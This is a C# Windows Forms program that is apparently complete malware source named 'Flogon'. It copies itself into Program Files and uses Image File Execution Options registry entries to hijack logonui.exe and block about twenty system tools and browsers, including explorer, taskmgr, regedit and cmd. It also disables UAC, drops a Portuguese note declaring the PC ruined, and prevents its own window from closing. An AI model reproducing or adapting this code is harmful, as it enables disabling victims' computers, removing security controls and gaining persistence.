using Microsoft.Win32;
using System;
using System.Collections.Generic;
using System.Drawing;
using System.Windows.Forms;
using System.IO;

namespace F_Logon
{
    public partial class Form1 : Form
    {
        public Form1()
        {
            InitializeComponent();
        }

        string local = @"C:\Program Files\Temp";

        string regcheck = @"Software\Flogon";
        string regImageFile = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";

        private void Form1_Load(object sender, EventArgs e)
        {
            this.BackColor = Color.White;
            TransparencyKey = Color.White;

            if (!Directory.Exists(local))
            {
                Directory.CreateDirectory(local);
            }

            using (RegistryKey key = Registry.CurrentUser.CreateSubKey(regcheck))
            {
                if (key.GetValue("FL") == null)
                {
                    try
                    {
                        File.Copy(Application.ExecutablePath.ToString(), local + @"\Flogon.exe");
                    }
                    catch {}

                    key.SetValue("FL", 1);
                    Infection();
                }
                else
                {
                    RegistryKey logonui = Registry.LocalMachine.CreateSubKey(regImageFile + @"\logonui.exe");
                    logonui.SetValue("Debugger", local + @"\Flogon.exe");
                    TeladeF telaf = new TeladeF();
                    telaf.Show();
                }
            }
        }

        public void Infection()
        {
            List<string> appsSys = new List<string>()
            {
                "explorer.exe", "msconfig.exe", "chrome.exe", "msedge.exe", "taskmgr.exe", "regedit.exe",
                "steam.exe", "userinit.exe", "firefox.exe", "brave.exe", "opera.exe", "mspaint.exe", "cmd.exe", "taskkill.exe", "tasklist.exe",
                "shutdown.exe", "wmplayer.exe", "iexplore.exe", "winword.exe", "excel.exe"                  
            };

            foreach (string app in appsSys)
            {
                RegistryKey key = Registry.LocalMachine.CreateSubKey(regImageFile + $@"\{app}");
                key.SetValue("Debugger", "FFFFFFFFFFFFLOGONX0C0000X3666.EXE");
            }

            RegistryKey logonui = Registry.LocalMachine.CreateSubKey(regImageFile + @"\logonui.exe");
            logonui.SetValue("Debugger", local + @"\Flogon.exe");

            using (RegistryKey uac = Registry.LocalMachine.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\System"))
            {
                uac.SetValue("EnableLUA", 0);
                uac.SetValue("FilterAdministratorToken", 1);
                uac.SetValue("ConsentPromptBehaviorAdmin", 0);
            }

            File.WriteAllText(Environment.GetFolderPath(Environment.SpecialFolder.Desktop) + @"\README_README_README.txt", "SEU PC FOI LASCADO PELO FLOGON.EXE" + Environment.NewLine +
                Environment.NewLine + "SE ESTÁ LENDO ISSO, NÃO TEM VOLTA, MEU NOBRE...");

        }

        private void Form1_FormClosing(object sender, FormClosingEventArgs e)
        {
            e.Cancel = true;
        }
    }
}
